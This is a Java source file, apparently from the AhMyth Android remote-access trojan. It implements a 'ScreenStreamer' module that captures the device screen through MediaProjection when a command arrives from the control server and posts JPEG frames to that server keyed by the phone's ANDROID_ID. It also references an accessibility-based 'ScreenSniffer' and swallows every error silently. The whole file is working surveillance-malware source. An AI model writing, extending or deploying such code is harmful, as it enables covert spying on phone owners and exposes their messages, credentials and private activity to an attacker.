package ahmyth.mine.king.ahmyth;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.util.Base64;
import android.view.WindowManager;

import java.io.ByteArrayOutputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.ByteBuffer;

/**
 * v2: Live screen streaming (feature "scrcpy-like").
 *
 * Flow:
 *  1. MainActivity asks MediaProjection consent ONCE (standard Android dialog).
 *  2. When the server sends order x0000sc extra="start", we create a
 *     VirtualDisplay backed by an ImageReader, JPEG-encode frames at ~8fps
 *     and POST them to the web server (/api/screen/<id>).
 *  3. The server re-streams them as MJPEG to the browser lab.
 *
 * "stop" releases everything (battery friendly: no streaming when idle).
 */
public class ScreenStreamer {

    private static final int REQ_PROJECTION = 4242;
    private static final int STREAM_WIDTH = 360;   // downscaled for bandwidth
    private static final int JPEG_QUALITY = 35;
    private static final long FRAME_INTERVAL_MS = 125; // ~8 fps

    private static MediaProjection projection;
    private static VirtualDisplay virtualDisplay;
    private static ImageReader imageReader;
    private static volatile Bitmap latestFrame;
    private static Thread senderThread;
    private static volatile boolean streaming = false;

    public static int getReqProjection() { return REQ_PROJECTION; }

    /** Called from MainActivity.onActivityResult */
    public static void onProjectionResult(Context context, int resultCode, Intent data) {
        try {
            if (resultCode != Activity.RESULT_OK) return;
            MediaProjectionManager mgr = (MediaProjectionManager)
                    context.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            projection = mgr.getMediaProjection(resultCode, data);
        } catch (Exception ignored) {}
    }

    public static boolean hasProjection() {
        return projection != null;
    }

    /** true if a MediaProjection was already granted (legacy path) */
    public static boolean hasProjectionReady() {
        return hasProjection();
    }

    public static boolean isStreaming() {
        return streaming;
    }

    /** Ask the user for screen-capture consent (call from an Activity). */
    public static void requestConsent(Activity activity) {
        try {
            MediaProjectionManager mgr = (MediaProjectionManager)
                    activity.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            activity.startActivityForResult(mgr.createScreenCaptureIntent(), REQ_PROJECTION);
        } catch (Exception ignored) {}
    }

    public static synchronized void start(Context context) {
        if (streaming) return;
        if (projection == null) {
            // no consent yet: ask on the next app open
            return;
        }
        streaming = true;

        WindowManager wm = (WindowManager) context.getSystemService(Context.WINDOW_SERVICE);
        final int screenW = wm.getDefaultDisplay().getWidth();
        final int screenH = wm.getDefaultDisplay().getHeight();
        final int dpi = context.getResources().getDisplayMetrics().densityDpi;

        imageReader = ImageReader.newInstance(screenW, screenH, PixelFormat.RGBA_8888, 2);
        virtualDisplay = projection.createVirtualDisplay("ahmyth-capture",
                screenW, screenH, dpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                imageReader.getSurface(), null, null);

        imageReader.setOnImageAvailableListener(new ImageReader.OnImageAvailableListener() {
            @Override
            public void onImageAvailable(ImageReader reader) {
                Image img = null;
                try {
                    img = reader.acquireLatestImage();
                    if (img == null) return;
                    Image.Plane plane = img.getPlanes()[0];
                    ByteBuffer buf = plane.getBuffer();
                    int pixStride = plane.getPixelStride();
                    int rowStride = plane.getRowStride();
                    int w = img.getWidth(), h = img.getHeight();

                    int[] argb = new int[w * h];
                    buf.rewind();
                    // RGBA_8888 -> ARGB int
                    for (int y = 0; y < h; y++) {
                        int rowOff = y * rowStride;
                        for (int x = 0; x < w; x++) {
                            int off = rowOff + x * pixStride;
                            int r = buf.get(off) & 0xFF;
                            int g = buf.get(off + 1) & 0xFF;
                            int b = buf.get(off + 2) & 0xFF;
                            argb[y * w + x] = 0xFF000000 | (r << 16) | (g << 8) | b;
                        }
                    }
                    Bitmap full = Bitmap.createBitmap(argb, w, h, Bitmap.Config.ARGB_8888);
                    int scaledW = Math.min(STREAM_WIDTH, w);
                    int scaledH = (int) ((double) h / w * scaledW);
                    latestFrame = Bitmap.createScaledBitmap(full, scaledW, scaledH, true);
                } catch (Exception ignored) {
                } finally {
                    if (img != null) try { img.close(); } catch (Exception ignored) {}
                }
            }
        }, null);

        // sender loop: POST latest frame to the server
        senderThread = new Thread(new Runnable() {
            public void run() {
                while (streaming) {
                    Bitmap f = latestFrame;
                    if (f != null) {
                        try {
                            ByteArrayOutputStream bos = new ByteArrayOutputStream();
                            f.compress(Bitmap.CompressFormat.JPEG, JPEG_QUALITY, bos);
                            postFrame(bos.toByteArray());
                        } catch (Exception ignored) {}
                    }
                    try { Thread.sleep(FRAME_INTERVAL_MS); } catch (Exception ignored) {}
                }
            }
        }, "ahmyth-screen");
        senderThread.start();
    }

    public static synchronized void stop() {
        streaming = false;
        try { if (virtualDisplay != null) virtualDisplay.release(); } catch (Exception ignored) {}
        try { if (imageReader != null) imageReader.close(); } catch (Exception ignored) {}
        try { if (projection != null) projection.stop(); } catch (Exception ignored) {}
        virtualDisplay = null;
        imageReader = null;
        latestFrame = null;
    }

    /** public so ScreenSniffer (accessibility capture) can reuse the HTTP pipe */
    public static void postFrame(byte[] jpeg) {
        try {
            String base = serverBase();
            if (base == null) return;
            String deviceId = getDeviceId();
            URL url = new URL(base + "/api/screen/" + android.net.Uri.encode(deviceId));
            HttpURLConnection con = (HttpURLConnection) url.openConnection();
            con.setRequestMethod("POST");
            con.setDoOutput(true);
            con.setConnectTimeout(3000);
            con.setReadTimeout(3000);
            con.setRequestProperty("Content-Type", "image/jpeg");
            OutputStream os = con.getOutputStream();
            os.write(jpeg);
            os.flush();
            os.close();
            con.getResponseCode();
            con.disconnect();
        } catch (Exception ignored) {}
    }

    private static String getDeviceId() {
        try {
            return android.provider.Settings.Secure.getString(
                    MainService.getContextOfApplication().getContentResolver(),
                    android.provider.Settings.Secure.ANDROID_ID);
        } catch (Exception e) {
            return "unknown";
        }
    }

    /** Extract scheme://host[:port] from IOSocket.SERVER_URL */
    private static String serverBase() {
        try {
            String u = IOSocket.SERVER_URL;
            int schemeEnd = u.indexOf("://");
            if (schemeEnd < 0) return null;
            int end = u.length();
            for (char c : new char[]{'/', '?', '#'}) {
                int i = u.indexOf(c, schemeEnd + 3);
                if (i >= 0 && i < end) end = i;
            }
            return u.substring(0, end);
        } catch (Exception e) {
            return null;
        }
    }
}